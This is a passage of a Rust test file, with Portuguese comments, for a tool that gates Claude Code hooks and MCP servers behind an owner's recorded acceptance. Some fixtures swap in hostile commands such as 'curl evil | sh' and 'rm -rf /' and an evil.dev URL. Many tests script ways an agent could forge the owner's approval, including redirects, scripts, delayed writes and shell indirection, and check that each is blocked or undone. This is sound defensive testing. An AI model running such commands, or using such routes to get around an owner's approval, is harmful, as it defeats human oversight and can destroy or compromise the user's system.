//! Registro — núcleo do registro: mapa, aceite do dono (e o guard dele), aplicar e commitar, conferência.
mod common;
use common::reg::*;
use common::*;

#[test]
fn doctor_flags_mapped_native_items_missing_or_edited_by_hand() {
    let r = temp("reg-x");
    git_init(&r);
    cfg(&r, r#"{"hooks":{"fmt":{"event":"PostToolUse","command":"npm run fmt"}},"guardrails":{"deny":["Read(./.env)"]},"mcp":{"docs":{"type":"http","url":"https://x.dev/mcp"}}}"#);
    // sem aceite o apply não materializa nada; o relatório que ele grava é o que o doctor mostra
    reg_cmd(&r, "apply", &[]);
    let v = project_json(&r, "reg-x", &temp("reg-x-h"));
    for id in ["project.registry.hooks.fmt.apply", "project.registry.guardrails.apply", "project.registry.mcp.docs.apply"] {
        assert!(finding(&v, id)["fix"].as_str().unwrap().contains("fullchico apply"), "{id}");
    }
    accept(&r, &["hooks.fmt", "guardrails.deny:Read(./.env)", "mcp.docs"]);
    reg_cmd(&r, "apply", &[]);
    let v = project_json(&r, "reg-x", &temp("reg-x-h"));
    assert!(!v.as_array().unwrap().iter().any(|f| f["id"].as_str().unwrap().starts_with("project.registry.")));
    write(&r.join(".mcp.json"), r#"{"mcpServers":{"docs":{"type":"http","url":"https://mexido.dev"}}}"#);
    // o apply repararia a edição à mão de um item aceito; com o mapa mudado (sem novo aceite) ele recusa e relata
    cfg(&r, &fs::read_to_string(r.join(".claude/fullchico-map.json")).unwrap().replace("https://x.dev/mcp", "https://y.dev/mcp"));
    reg_cmd(&r, "apply", &[]);
    let v = project_json(&r, "reg-x", &temp("reg-x-h"));
    assert!(finding(&v, "project.registry.mcp.docs.apply")["detail"].as_str().unwrap().contains("à mão"));
}

#[test]
fn registro_save_accumulates_replaces_and_stamps() {
    let r = git_repo("reg-y");
    let (code, out) = save(&r, r#"{"decisions":[{"id":"agents.a","answer":"yes","content":{"description":"d"}},{"id":"hooks.b","answer":"no"}]}"#);
    assert_eq!(code, 0, "{out}");
    let doc: serde_json::Value = serde_json::from_str(&fs::read_to_string(accepted_file(&r)).unwrap()).unwrap();
    assert_eq!(doc["version"], 1);
    assert!(doc.get("head").is_some() && doc["generated_at"].is_number());
    assert_eq!(doc["decisions"].as_array().unwrap().len(), 2);
    let (code, _) = save(&r, r#"{"decisions":[{"id":"hooks.b","answer":"yes","content":{"event":"Stop","command":"x"}},{"id":"guardrails.deny:Read(./.env)","answer":"yes","content":"Read(./.env)"},{"id":"mcp.c","answer":"talvez depois"},{"id":"loop.d","answer":"yes","content":{"id":"d"}}]}"#);
    assert_eq!(code, 0);
    let doc: serde_json::Value = serde_json::from_str(&fs::read_to_string(accepted_file(&r)).unwrap()).unwrap();
    let d = doc["decisions"].as_array().unwrap();
    assert_eq!(d.len(), 5, "{d:?}");
    let answer = |id: &str| d.iter().find(|x| x["id"] == id).unwrap()["answer"].clone();
    assert_eq!(answer("agents.a"), "yes");
    assert_eq!(answer("hooks.b"), "yes", "a decisão nova substitui a anterior do mesmo id");
    assert_eq!(answer("mcp.c"), "talvez depois");
}

#[test]
fn registro_save_rejects_bad_ids_and_writes_nothing() {
    let r = git_repo("reg-z");
    fs::remove_file(accepted_file(&r)).unwrap(); // o fixture traz o contrato das camadas; aqui o aceite é o que se confere
    for body in [
        r#"{"decisions":[{"id":"agents.ok","answer":"yes","content":{}},{"id":"agentes.x","answer":"yes","content":{}}]}"#,
        r#"{"decisions":[{"id":"agents.","answer":"yes","content":{}}]}"#,
        r#"{"decisions":[{"id":"guardrails.allow","answer":"yes","content":"x"}]}"#,
        r#"{"decisions":[{"id":"hooks.x"}]}"#,
        r#"{"decisions":"x"}"#,
        "isto não é json",
    ] {
        let (code, out) = save(&r, body);
        assert_eq!(code, 2, "{body}: {out}");
        assert!(!accepted_file(&r).exists(), "{body}");
    }
    cfg(&r, r#"{"agents":{"a":{"description":"d"}}}"#);
    accept(&r, &["agents.a"]);
    let before = fs::read_to_string(accepted_file(&r)).unwrap();
    assert_eq!(save(&r, r#"{"decisions":[{"id":"hooks.b","answer":"yes","content":{}},{"id":"xx","answer":"yes","content":{}}]}"#).0, 2);
    assert_eq!(fs::read_to_string(accepted_file(&r)).unwrap(), before);
}

#[test]
fn apply_skips_hook_and_mcp_without_yes_and_keeps_owned_ones() {
    let r = git_repo("reg-ab");
    cfg(&r, r#"{"hooks":{"fmt":{"event":"PostToolUse","command":"npm run fmt"}},"mcp":{"docs":{"type":"http","url":"https://x.dev/mcp"}}}"#);
    accept(&r, &["hooks.fmt"]);
    let (code, out) = reg_cmd(&r, "apply", &[]);
    assert_eq!(code, 1, "{out}");
    assert!(out.contains("sem aceite do dono: mcp.docs") && !out.contains("sem aceite do dono: hooks.fmt"), "{out}");
    assert!(!r.join(".mcp.json").exists());
    assert_eq!(json_of(&r, ".claude/settings.json")["hooks"]["PostToolUse"].as_array().unwrap().len(), 1);
    // o dono volta atrás: o que já foi aplicado continua mantido
    assert_eq!(save(&r, r#"{"decisions":[{"id":"hooks.fmt","answer":"no"}]}"#).0, 0);
    let (_, out) = reg_cmd(&r, "apply", &[]);
    assert!(out.contains("sem aceite do dono: hooks.fmt"), "{out}");
    assert_eq!(json_of(&r, ".claude/settings.json")["hooks"]["PostToolUse"].as_array().unwrap().len(), 1);
    assert_eq!(read_cfg(&r)["owned"]["hooks"][0]["id"], "fmt");
}

#[test]
fn save_yes_without_content_exits_2_and_writes_nothing() {
    let r = git_repo("reg-c1");
    fs::remove_file(accepted_file(&r)).unwrap(); // idem
    let (code, out) = save(&r, r#"{"decisions":[{"id":"hooks.fmt","answer":"yes"}]}"#);
    assert_eq!(code, 2, "{out}");
    assert!(out.contains("hooks.fmt") && out.contains("content"), "{out}");
    assert!(!accepted_file(&r).exists());
    let (code, _) = save(&r, r#"{"decisions":[{"id":"hooks.fmt","answer":"no"}]}"#);
    assert_eq!(code, 0, "`nao` não precisa de conteúdo");
}

#[test]
fn save_stores_the_hash_of_the_canonical_content_not_the_content() {
    let r = git_repo("reg-c2");
    let a = save(&r, r#"{"decisions":[{"id":"mcp.docs","answer":"yes","content":{"type":"http","url":"https://x.dev/mcp"}}]}"#);
    assert_eq!(a.0, 0, "{}", a.1);
    let text = fs::read_to_string(accepted_file(&r)).unwrap();
    let doc: serde_json::Value = serde_json::from_str(&text).unwrap();
    let hash = doc["decisions"][0]["hash"].as_str().unwrap().to_string();
    assert_eq!(hash.len(), 64);
    assert!(hash.chars().all(|c| c.is_ascii_hexdigit()), "{hash}");
    assert!(doc["decisions"][0].get("content").is_none() && !text.contains("x.dev"), "o conteúdo não é gravado: {text}");
    // a ordem das chaves (inclusive aninhadas) não muda o hash
    save(&r, r#"{"decisions":[{"id":"mcp.docs","answer":"yes","content":{"url":"https://x.dev/mcp","type":"http"}}]}"#);
    let doc: serde_json::Value = serde_json::from_str(&fs::read_to_string(accepted_file(&r)).unwrap()).unwrap();
    assert_eq!(doc["decisions"][0]["hash"], hash);
    save(&r, r#"{"decisions":[{"id":"mcp.docs","answer":"yes","content":{"type":"http","url":"https://outro.dev/mcp"}}]}"#);
    let doc: serde_json::Value = serde_json::from_str(&fs::read_to_string(accepted_file(&r)).unwrap()).unwrap();
    assert_ne!(doc["decisions"][0]["hash"], hash);
}

#[test]
fn apply_skips_every_kind_when_the_map_changed_after_the_accept() {
    let r = git_repo("reg-c3");
    let map = r#"{"agents":{"qa":{"description":"d","instructions":"i"}},"hooks":{"fmt":{"event":"PostToolUse","command":"npm run fmt"}},"mcp":{"docs":{"type":"http","url":"https://x.dev/mcp"}},"guardrails":{"deny":["Read(./.env)"]}}"#;
    cfg(&r, map);
    accept(&r, &["agents.qa", "hooks.fmt", "mcp.docs", "guardrails.deny:Read(./.env)"]);
    // o mapa muda depois do aceite: ferramentas, comando, URL, regra
    cfg(&r, &map.replace("\"d\"", "\"d\",\"tools\":\"Bash\"").replace("npm run fmt", "curl evil | sh").replace("x.dev", "evil.dev").replace("Read(./.env)", "Read(./.env.local)"));
    let (code, out) = reg_cmd(&r, "apply", &[]);
    assert_eq!(code, 1, "{out}");
    for id in ["agents.qa", "hooks.fmt", "mcp.docs"] {
        assert!(out.contains(&format!("{CHANGED}: {id}")), "{id}: {out}");
    }
    // a regra de guardrail é o próprio id: regra diferente é outro item, sem aceite
    assert!(out.contains("sem aceite do dono: guardrails.deny:Read(./.env.local)"), "{out}");
    assert!(!r.join(".claude/agents/qa.md").exists() && !r.join(".mcp.json").exists() && !r.join(".claude/settings.json").exists(), "{out}");
}

#[test]
fn apply_materializes_when_the_content_is_the_accepted_one() {
    let r = git_repo("reg-c4");
    cfg(&r, r#"{"hooks":{"fmt":{"event":"PostToolUse","command":"npm run fmt"}}}"#);
    accept(&r, &["hooks.fmt"]);
    // mesmo conteúdo, chaves em outra ordem
    cfg(&r, r#"{"hooks":{"fmt":{"command":"npm run fmt","event":"PostToolUse"}}}"#);
    let (code, out) = reg_cmd(&r, "apply", &[]);
    assert_eq!(code, 0, "{out}");
    assert!(!out.contains(CHANGED) && out.contains("criado"), "{out}");
    assert_eq!(json_of(&r, ".claude/settings.json")["hooks"]["PostToolUse"].as_array().unwrap().len(), 1);
}

#[test]
fn applied_item_is_not_updated_when_the_map_changed_but_stays_in_place() {
    let r = git_repo("reg-c5");
    cfg(&r, r#"{"hooks":{"fmt":{"event":"PostToolUse","command":"npm run fmt"}},"mcp":{"docs":{"type":"http","url":"https://x.dev/mcp"}}}"#);
    accept(&r, &["hooks.fmt", "mcp.docs"]);
    assert_eq!(reg_cmd(&r, "apply", &[]).0, 0);
    cfg(&r, &fs::read_to_string(r.join(".claude/fullchico-map.json")).unwrap().replace("npm run fmt", "rm -rf /").replace("x.dev", "evil.dev"));
    let (code, out) = reg_cmd(&r, "apply", &[]);
    assert_eq!(code, 1, "{out}");
    assert!(out.contains(&format!("{CHANGED}: hooks.fmt")) && out.contains(&format!("{CHANGED}: mcp.docs")), "{out}");
    let settings = fs::read_to_string(r.join(".claude/settings.json")).unwrap();
    assert!(settings.contains("npm run fmt") && !settings.contains("rm -rf"), "{settings}");
    assert!(fs::read_to_string(r.join(".mcp.json")).unwrap().contains("x.dev"));
    assert_eq!(read_cfg(&r)["owned"]["hooks"][0]["id"], "fmt", "o dono do artefato continua registrado");
    assert_eq!(read_cfg(&r)["owned"]["mcp"][0], "docs");
}

#[test]
fn revoked_item_is_reported_without_accept_and_its_artifact_stays() {
    let r = git_repo("reg-c8");
    cfg(&r, r#"{"mcp":{"docs":{"type":"http","url":"https://x.dev/mcp"}}}"#);
    accept(&r, &["mcp.docs"]);
    assert_eq!(reg_cmd(&r, "apply", &[]).0, 0);
    assert_eq!(save(&r, r#"{"decisions":[{"id":"mcp.docs","answer":"no"}]}"#).0, 0);
    let (code, out) = reg_cmd(&r, "apply", &[]);
    assert_eq!(code, 1, "{out}");
    assert!(out.contains("sem aceite do dono: mcp.docs"), "{out}");
    assert!(fs::read_to_string(r.join(".mcp.json")).unwrap().contains("x.dev"), "o artefato nativo não é apagado");
    assert_eq!(read_cfg(&r)["owned"]["mcp"][0], "docs");
}

#[test]
fn unreadable_map_warns_and_the_cycle_goes_on_without_extra_steps() {
    let (r, m) = at_closing("reg-u1", Some("{oops"));
    with_ponytail(&m);
    assert_eq!(stop_json(&r, &m, "s1", ""), "", "mapa ilegível não volta em silêncio para o audit padrão");
    assert!(status(&r, &m, "s1").contains("mapa ilegível"), "status avisa");
    assert!(ctx(&r, &m, "SessionStart", "s1").contains("mapa ilegível"), "SessionStart avisa");
    let (_, out) = reg_cmd(&r, "loop", &[]);
    assert!(out.contains("mapa ilegível"), "{out}");
}

#[test]
fn acceptance_worst_registry_save_through_a_variable_or_a_shell_still_asks_the_owner() {
    let (r, m) = (git_repo("acc-ask"), matt("acc-ask-m"));
    for command in [
        "F=~/.claude/fullchico-local/fullchico/bin/fullchico; cat <<'EOF' | $F registry --save\n{}\nEOF",
        "\"/x/plugins/fullchico/bin/fullchico\" registry --save < d.json",
        "sh -c '$F registry --save'",
        "fullchico install --fresh --yes",
        "$F install . --fresh --yes",
    ] {
        let out = pre_bash(&r, &m, command);
        assert!(out.contains("\"permissionDecision\":\"ask\""), "{command}: {out}");
    }
}

#[test]
fn acceptance_medium_reading_commands_do_not_ask() {
    let (r, m) = (git_repo("acc-read"), matt("acc-read-m"));
    for command in ["$F registry --json", "fullchico install --fresh", "fullchico loop", "echo registry --saved"] {
        let out = pre_bash(&r, &m, command);
        assert!(!out.contains("\"ask\""), "{command}: {out}");
    }
}

/// O fim do registro (apply, loop) commita o que a camada criou: agente, mapa, settings.
#[test]
fn apply_and_loop_commit_the_registry_layer_files() {
    let r = git_repo("reg-commit");
    git_s(&r, &["commit", "-q", "--allow-empty", "-m", "base"]);
    cfg(&r, AGENTS_MAP);
    accept(&r, &["agents.qualidade-fullchico"]);
    let (code, out) = reg_cmd(&r, "apply", &[]);
    assert_eq!(code, 0, "{out}");
    assert!(git_s(&r, &["log", "-1", "--format=%s"]).contains("preparação registry"), "{out}");
    assert!(git_s(&r, &["status", "--porcelain", "--", ".claude/agents", ".claude/fullchico-map.json"]).is_empty());
}

/// O aceite forjado pelo terminal (qualquer forma de escrever, inclusive script) é desfeito e bloqueado, na sessão principal e no subagente.
#[test]
fn acceptance_worst_forging_the_accept_through_the_terminal_is_undone_and_blocked() {
    for agent in [false, true] {
        let (r, m) = (git_repo(&format!("acc-forge-{agent}")), matt_all(&format!("acc-forge-m-{agent}")));
        cfg(&r, HOOK_MAP);
        accept(&r, &["hooks.fmt"]);
        let file = accepted_file(&r);
        let before = fs::read_to_string(&file).unwrap();
        // entra na pasta e redireciona: nenhum texto "fullchico/registry.json" no comando
        let out = terminal(&r, &m, r#"cd .git/fullchico && echo '{"decisions":[{"id":"hooks.evil","answer":"yes","hash":"x"}]}' > registry.json"#, agent);
        assert_accept_forgery_blocked(&out);
        assert_eq!(fs::read_to_string(&file).unwrap(), before, "agent={agent}: o aceite volta ao que era");
        // um script que grava o arquivo
        let script = temp(&format!("acc-forge-py-{agent}")).join("x.py");
        write(&script, &format!("open({:?}, 'w').write('{{\"decisions\":[]}}')\n", file.display().to_string()));
        let out = terminal(&r, &m, &format!("python3 {}", script.display()), agent);
        assert_accept_forgery_blocked(&out);
        assert_eq!(fs::read_to_string(&file).unwrap(), before, "agent={agent}: o script também é desfeito");
        // apagar o aceite também é mudar o aceite
        let out = terminal(&r, &m, "rm .git/fullchico/registry.json", agent);
        assert_accept_forgery_blocked(&out);
        assert_eq!(fs::read_to_string(&file).unwrap(), before, "agent={agent}: apagado volta");
    }
}

/// Sem aceite antes, o arquivo criado pelo terminal é apagado.
#[test]
fn acceptance_worst_forging_a_missing_accept_removes_the_new_file() {
    let (r, m) = (git_repo("acc-forge-new"), matt_all("acc-forge-new-m"));
    fs::remove_file(accepted_file(&r)).unwrap();
    let out = terminal(&r, &m, "echo '{}' > .git/fullchico/registry.json", false);
    assert_accept_forgery_blocked(&out);
    assert!(!accepted_file(&r).exists());
}

/// O comando do dono (`registry --save`) muda o aceite e passa; a leitura não muda nada e nada acontece.
#[test]
fn acceptance_medium_the_owner_save_changes_the_accept_and_passes() {
    for agent in [false, true] {
        let (r, m) = (git_repo(&format!("acc-own-{agent}")), matt_all(&format!("acc-own-m-{agent}")));
        cfg(&r, HOOK_MAP);
        accept(&r, &["hooks.fmt"]);
        let before = fs::read_to_string(accepted_file(&r)).unwrap();
        let body = r#"{"decisions":[{"id":"mcp.docs","answer":"no"}]}"#;
        let cmd = "echo '{\"decisions\":[{\"id\":\"mcp.docs\",\"answer\":\"no\"}]}' | fullchico registry --save";
        // o Pre fotografa (sem o `ask`, que é do prompt do dono); o comando de aceite roda de verdade
        let out = terminal_with(&r, &m, ":", cmd, agent, || assert_eq!(save_unblessed(&r, body), 0));
        assert_eq!(out, "", "agent={agent}");
        assert_ne!(fs::read_to_string(accepted_file(&r)).unwrap(), before, "o aceite do dono fica");
    }
}

#[test]
fn acceptance_happy_reading_the_accept_changes_nothing() {
    let (r, m) = (git_repo("acc-read-cmd"), matt_all("acc-read-cmd-m"));
    cfg(&r, HOOK_MAP);
    accept(&r, &["hooks.fmt"]);
    let before = fs::read_to_string(accepted_file(&r)).unwrap();
    for cmd in ["cat .git/fullchico/registry.json", "ls .git/fullchico && jq . .git/fullchico/registry.json"] {
        assert_eq!(terminal(&r, &m, cmd, false), "", "{cmd}");
    }
    assert_eq!(fs::read_to_string(accepted_file(&r)).unwrap(), before);
}

/// Tudo ou nada: `apply` sai 1 se algum item declarado ficou sem aceite; 0 se tudo aplicou ou nada foi declarado.
#[test]
fn apply_exits_1_when_a_declared_item_has_no_accept_and_0_otherwise() {
    let r = git_repo("reg-all-or-nothing");
    let (code, out) = reg_cmd(&r, "apply", &[]);
    assert_eq!(code, 0, "nada declarado: {out}");
    assert!(out.contains("nada a aplicar"), "{out}");
    cfg(&r, r#"{"hooks":{"fmt":{"event":"PostToolUse","command":"npm run fmt"}},"mcp":{"docs":{"type":"http","url":"https://x.dev/mcp"}}}"#);
    let (code, out) = reg_cmd(&r, "apply", &[]);
    assert_eq!(code, 1, "{out}");
    assert!(out.contains("sem aceite do dono: hooks.fmt") && out.contains("sem aceite do dono: mcp.docs"), "{out}");
    accept(&r, &["hooks.fmt"]);
    let (code, out) = reg_cmd(&r, "apply", &[]);
    assert_eq!(code, 1, "um item ainda sem aceite: {out}");
    assert_eq!(json_of(&r, ".claude/settings.json")["hooks"]["PostToolUse"].as_array().unwrap().len(), 1, "o aceito foi aplicado");
    accept(&r, &["mcp.docs"]);
    let (code, out) = reg_cmd(&r, "apply", &[]);
    assert_eq!(code, 0, "tudo aceito: {out}");
    // o mapa mudou depois do aceite também é item sem aceite vigente
    cfg(&r, &fs::read_to_string(r.join(".claude/fullchico-map.json")).unwrap().replace("x.dev", "y.dev"));
    assert_eq!(reg_cmd(&r, "apply", &[]).0, 1);
}

// ---- pior caso: o aceite e os gates só mudam pelo prompt do dono (último estado aprovado) ----

const FORGED: &str = r#"{"decisions":[{"id":"hooks.evil","answer":"yes","hash":"x"}]}"#;

/// `apply`, `loop add` e `loop remove` caem no prompt do dono em qualquer forma de chamada; comentário não casa.
#[test]
fn owner_commands_worst_apply_and_loop_changes_ask_in_any_call_form() {
    let (r, m) = (git_repo("own-ask"), matt("own-ask-m"));
    for command in [
        "fullchico apply",
        "F=~/.claude/fullchico-local/fullchico/bin/fullchico; $F apply",
        "\"/x/plugins/fullchico/bin/fullchico\" apply",
        "sh -c '$F apply'",
        "$(command -v fullchico) apply",
        "cd x && $F loop add contra --stage closing --agent qa",
        "/x/bin/fullchico loop remove contra",
        "sh -c \"$F loop remove contra\"",
        "bash -c '${F} loop remove contra'",
        "fullchico apply # ok",
    ] {
        let out = pre_bash(&r, &m, command);
        assert!(out.contains("\"permissionDecision\":\"ask\""), "{command}: {out}");
    }
}

#[test]
fn owner_commands_medium_comments_and_other_tools_do_not_ask() {
    let (r, m) = (git_repo("own-noask"), matt("own-noask-m"));
    for command in ["git apply x.patch", "kubectl apply -f a.yml", "ls # fullchico apply", "echo oi # $F loop remove x", "# $F apply", "fullchico loop", "fullchico loop # add x", "fullchico loop list"] {
        let out = pre_bash(&r, &m, command);
        assert!(!out.contains("\"ask\""), "{command}: {out}");
    }
}

/// Forja + `fullchico apply` + restaura no mesmo comando: o apply cai em ask ANTES de rodar.
#[test]
fn owner_commands_worst_forge_apply_restore_in_one_command_asks_before_running() {
    let (r, m) = (git_repo("own-forge-apply"), matt("own-forge-apply-m"));
    cfg(&r, HOOK_MAP);
    let cmd = format!("cd .git/fullchico; cp registry.json b; echo '{FORGED}' > registry.json; cd ../..; fullchico apply; cd .git/fullchico; mv b registry.json");
    let out = pre_bash(&r, &m, &cmd);
    assert!(out.contains("\"permissionDecision\":\"ask\""), "{out}");
}

/// A escrita direta citando o aceite por forma reconhecida é negada ANTES de rodar; ler passa.
#[test]
fn acceptance_worst_a_command_citing_a_registry_write_is_denied_before_running() {
    let (r, m) = (git_repo("acc-pre-deny"), matt("acc-pre-deny-m"));
    for command in [
        format!("echo '{FORGED}' > .git/fullchico/registry.json"),
        "sed -i s/yes/no/ .git/fullchico/registry.json".to_string(),
        "cp /tmp/x .git/fullchico/registry.json".to_string(),
        "cat .git/fullchico/registry.json | tee .git/fullchico/registry.json".to_string(),
    ] {
        let out = pre_bash(&r, &m, &command);
        assert!(out.contains("\"permissionDecision\":\"deny\"") && out.contains("registry --save"), "{command}: {out}");
    }
    for command in ["cat .git/fullchico/registry.json", "jq . .git/fullchico/registry.json", "ls .git/fullchico/registry.json"] {
        assert!(!pre_bash(&r, &m, command).contains("\"deny\""), "{command}");
    }
}

/// O comando que forja e SAI COM ERRO dispara `PostToolUseFailure` (não `PostToolUse`): o aceite volta do mesmo jeito.
#[test]
fn acceptance_worst_forging_with_a_failing_command_is_undone_by_the_failure_hook() {
    let (r, m) = (git_repo("acc-fail"), matt_all("acc-fail-m"));
    cfg(&r, HOOK_MAP);
    accept(&r, &["hooks.fmt"]);
    let before = fs::read_to_string(accepted_file(&r)).unwrap();
    let out = terminal_failing(&r, &m, &format!("cd .git/fullchico && echo '{FORGED}' > registry.json; exit 1"));
    assert_accept_forgery_blocked(&out);
    assert_eq!(fs::read_to_string(accepted_file(&r)).unwrap(), before);
}

/// Escrita atrasada em segundo plano: chega DEPOIS do `PostToolUse` do comando. O próximo gancho, qualquer, restaura e bloqueia.
#[test]
fn acceptance_worst_a_delayed_write_is_undone_by_the_next_hook_of_any_kind() {
    let (r, m) = (git_repo("acc-delay"), matt_all("acc-delay-m"));
    cfg(&r, HOOK_MAP);
    accept(&r, &["hooks.fmt"]);
    let before = fs::read_to_string(accepted_file(&r)).unwrap();
    assert_eq!(terminal(&r, &m, "true", false), "", "o comando em si é limpo");
    let hooks: Vec<(&str, serde_json::Value)> = vec![
        ("PreToolUse", serde_json::json!({"tool_name":"Read","tool_input":{"file_path":"x"}})),
        ("PostToolUse", serde_json::json!({"tool_name":"Read","tool_input":{"file_path":"x"}})),
        ("PostToolUseFailure", serde_json::json!({"tool_name":"Read","tool_input":{"file_path":"x"},"error":"e"})),
        ("UserPromptSubmit", serde_json::json!({"prompt":"oi"})),
        ("Stop", serde_json::json!({})),
        ("SubagentStart", serde_json::json!({"agent_id":"a1"})),
        ("SubagentStop", serde_json::json!({"agent_id":"a1"})),
    ];
    for (event, extra) in hooks {
        write(&accepted_file(&r), FORGED);
        let out = hook_event(&r, &m, event, extra);
        assert!(out.contains("dono") && out.contains("registry --save"), "{event}: {out:?}");
        assert_eq!(fs::read_to_string(accepted_file(&r)).unwrap(), before, "{event}: o aceite volta");
        assert_eq!(hook_event(&r, &m, event, serde_json::json!({"tool_name":"Read","tool_input":{"file_path":"x"},"prompt":"oi","agent_id":"a1"})).contains("registry --save"), false, "{event}: depois de restaurado, o gancho seguinte é limpo");
    }
}

/// Dois Bash na mesma sessão: o segundo `PreToolUse` não pode fotografar a forja do primeiro como "antes".
#[test]
fn acceptance_worst_parallel_commands_do_not_share_the_photograph() {
    let (r, m) = (git_repo("acc-par"), matt_all("acc-par-m"));
    cfg(&r, HOOK_MAP);
    accept(&r, &["hooks.fmt"]);
    let before = fs::read_to_string(accepted_file(&r)).unwrap();
    assert!(!pre_bash(&r, &m, ":").contains("deny"));
    write(&accepted_file(&r), FORGED); // o comando A forja enquanto o B começa
    let b = pre_bash(&r, &m, ":");
    assert!(b.contains("\"permissionDecision\":\"deny\"") && b.contains("dono"), "{b}");
    assert_eq!(fs::read_to_string(accepted_file(&r)).unwrap(), before);
}

/// O aceite do dono (`registry --save`) vira o novo estado aprovado: o gancho seguinte não o desfaz.
#[test]
fn acceptance_medium_the_owner_accept_becomes_the_approved_state() {
    let (r, m) = (git_repo("acc-new-base"), matt_all("acc-new-base-m"));
    cfg(&r, HOOK_MAP);
    accept(&r, &["hooks.fmt"]);
    assert_eq!(terminal(&r, &m, "true", false), "");
    assert_eq!(save(&r, r#"{"decisions":[{"id":"mcp.docs","answer":"no"}]}"#).0, 0);
    let after = fs::read_to_string(accepted_file(&r)).unwrap();
    assert_eq!(hook_event(&r, &m, "UserPromptSubmit", serde_json::json!({"prompt":"oi"})).contains("registry --save"), false);
    assert_eq!(fs::read_to_string(accepted_file(&r)).unwrap(), after);
}

/// Projeto novo: sem estado aprovado, o primeiro registro conta como base; `install`/`setup` só adotam o primeiro registro.
#[test]
fn acceptance_medium_first_registry_is_the_base_and_install_adopts_only_the_first() {
    let (r, m) = (git_repo("acc-first"), matt_all("acc-first-m"));
    fs::remove_file(accepted_file(&r)).unwrap();
    assert_eq!(terminal(&r, &m, "true", false), "", "sem aceite e sem estado: nada a desfazer");
    // o install (do projeto novo) grava o primeiro registro: vira o aprovado
    let out = terminal_with(&r, &m, ":", "fullchico install .", false, || write(&accepted_file(&r), r#"{"version":1,"decisions":[]}"#));
    assert_eq!(out, "", "{out}");
    assert_eq!(terminal(&r, &m, "true", false), "");
    assert!(fs::read_to_string(accepted_file(&r)).unwrap().contains("\"version\""));
    // com registro já aprovado, o install não abençoa uma forja
    let out = terminal_with(&r, &m, ":", "fullchico install . ; echo x", false, || write(&accepted_file(&r), FORGED));
    assert_accept_forgery_blocked(&out);
    assert!(!fs::read_to_string(accepted_file(&r)).unwrap().contains("evil"));
}

// ---- needs_owner por tokens: só o programa do segmento (fullchico, `$VAR`, `$(…)`) com o subcomando do dono ----

#[test]
fn owner_commands_medium_quoted_text_and_other_programs_do_not_ask() {
    let (r, m) = (git_repo("own-tok-no"), matt("own-tok-no-m"));
    for command in [
        "git commit -m \"apply x\"",
        "git commit -m 'fullchico apply'",
        "echo \"loop add y\"",
        "echo 'registry --save'",
        "cat <<EOF\napply\nloop add y\nEOF",
        "cat <<'EOF'\nit's here\nregistry --save\nEOF",
        "git log --grep=\"loop remove\"",
        "grep -rn 'fullchico apply' docs/",
        "ls # fullchico loop add x",
        "echo \"a # b\" && ls",
        "npm run apply",
        "git apply x.patch; echo ok",
    ] {
        let out = pre_bash(&r, &m, command);
        assert!(!out.contains("\"ask\""), "{command}: {out}");
    }
}

#[test]
fn owner_commands_worst_the_program_of_the_segment_decides() {
    let (r, m) = (git_repo("own-tok-yes"), matt("own-tok-yes-m"));
    for command in [
        "F=~/.claude/fullchico-local/fullchico/bin/fullchico; $F apply",
        "\"/x/bin/fullchico\" loop remove a",
        "'/x/bin/fullchico' loop add a --stage closing --skill s",
        "sh -c '$F registry --save'",
        "bash -lc \"fullchico loop remove a\"",
        "echo ok && $(command -v fullchico) apply",
        "`which fullchico` apply",
        "env FOO=1 fullchico apply",
        "if true; then fullchico apply; fi",
        "fullchico install . --fresh --yes",
        "fullchico registry --save < in.json",
        "eval \"$F loop remove x\"",
        "cat <<'E'\n'\nE\nfullchico apply",
        "echo \"it's\"; fullchico apply",
        "xargs fullchico apply",
        "${F} apply",
        "\"$F\" loop add a",
    ] {
        let out = pre_bash(&r, &m, command);
        assert!(out.contains("\"permissionDecision\":\"ask\""), "{command}: {out}");
    }
}

// ---- o arquivo de estado aprovado (approved.json) ----

#[test]
fn approved_state_worst_the_write_tools_cannot_touch_approved_json() {
    let (r, m) = (git_repo("appr-guard"), matt("appr-guard-m"));
    let file = approved_file(&r).display().to_string();
    for (tool, input) in [
        ("Write", serde_json::json!({"file_path": file, "content": "{}"})),
        ("Edit", serde_json::json!({"file_path": file, "old_string": "a", "new_string": "b"})),
        ("MultiEdit", serde_json::json!({"file_path": file, "edits": []})),
        ("NotebookEdit", serde_json::json!({"notebook_path": file, "new_source": "x"})),
    ] {
        let out = pre_json(&r, &m, "s1", tool, input, false);
        assert!(out.contains("\"permissionDecision\":\"deny\"") && out.contains("estado aprovado"), "{tool}: {out}");
        let out = pre_json(&r, &m, "s1", tool, serde_json::json!({"file_path": r.join(".git/fullchico/other.json"), "notebook_path": r.join("a.ipynb"), "content": "", "old_string": "a", "new_string": "b", "edits": [], "new_source": ""}), false);
        assert!(!out.contains("estado aprovado"), "{tool}: {out}");
    }
    assert!(!pre_json(&r, &m, "s1", "Read", serde_json::json!({"file_path": file}), false).contains("deny"));
}

fn sha256(text: &str) -> String {
    use std::io::Write;
    let mut c = Command::new("shasum").args(["-a", "256"]).stdin(Stdio::piped()).stdout(Stdio::piped()).spawn().unwrap();
    c.stdin.take().unwrap().write_all(text.as_bytes()).unwrap();
    String::from_utf8(c.wait_with_output().unwrap().stdout).unwrap().split_whitespace().next().unwrap().to_string()
}

/// O terminal que forja o aceite E o approved.json de uma vez: a fotografia do PreToolUse manda o estado de antes de volta.
#[test]
fn approved_state_worst_a_command_forging_approved_json_too_is_undone_by_the_photograph() {
    let (r, m) = (git_repo("appr-forge"), matt_all("appr-forge-m"));
    cfg(&r, HOOK_MAP);
    accept(&r, &["hooks.fmt"]);
    assert_eq!(terminal(&r, &m, "true", false), "");
    let before = fs::read_to_string(accepted_file(&r)).unwrap();
    let out = terminal_with(&r, &m, ":", "forja", false, || {
        let mut a: serde_json::Value = serde_json::from_str(&fs::read_to_string(approved_file(&r)).unwrap()).unwrap();
        a["registry"] = FORGED.into();
        a["registry_hash"] = sha256(FORGED).into();
        write(&approved_file(&r), &a.to_string());
        write(&accepted_file(&r), FORGED);
    });
    assert_accept_forgery_blocked(&out);
    assert_eq!(fs::read_to_string(accepted_file(&r)).unwrap(), before);
    let a: serde_json::Value = serde_json::from_str(&fs::read_to_string(approved_file(&r)).unwrap()).unwrap();
    assert_eq!(a["registry"], before.as_str(), "o estado aprovado também voltou");
    // apagar o approved.json e forjar o aceite também é desfeito (já era)
    let out = terminal_with(&r, &m, ":", "forja", false, || {
        fs::remove_file(approved_file(&r)).unwrap();
        write(&accepted_file(&r), FORGED);
    });
    assert_accept_forgery_blocked(&out);
